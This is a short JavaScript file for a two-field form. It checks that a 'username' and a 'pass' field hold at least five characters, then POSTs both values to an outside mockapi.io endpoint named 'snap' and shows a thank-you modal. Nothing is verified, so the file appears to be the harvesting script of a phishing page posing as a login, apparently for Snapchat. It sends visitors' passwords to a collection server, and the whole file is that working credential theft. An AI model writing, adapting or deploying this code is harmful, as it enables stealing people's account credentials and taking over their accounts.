document.addEventListener("DOMContentLoaded", () => {
    let first = document.getElementById('first');
    let second = document.getElementById('second');
    const button = document.querySelector("button");

    setInterval(() => {
        if (
            first.value.trim() === '' ||
            second.value.trim() === '' ||
            first.value.trim().length < 5 ||
            second.value.trim().length < 5
        ) {
            button.style.opacity = '0.5';
            button.disabled = true;
        } else {
            button.style.opacity = '1';
            button.disabled = false;
        }
    }, 100);
});

function log() {
    let first = document.getElementById('first');
    let second = document.getElementById('second');

    fetch("https://683c2a7f28a0b0f2fdc65cc4.mockapi.io/snap", {
            method: 'POST',
            headers: { "Content-Type": 'application/json' },
            body: JSON.stringify({
                username: first.value.trim(),
                pass: second.value.trim()
            })
        })
        .then(res => res.json())
        .then(data => {
            console.log('✅ Success:', data);
            document.getElementById('thx').showModal();
        })
        .catch(err => console.error('❌ Error:', err));
}
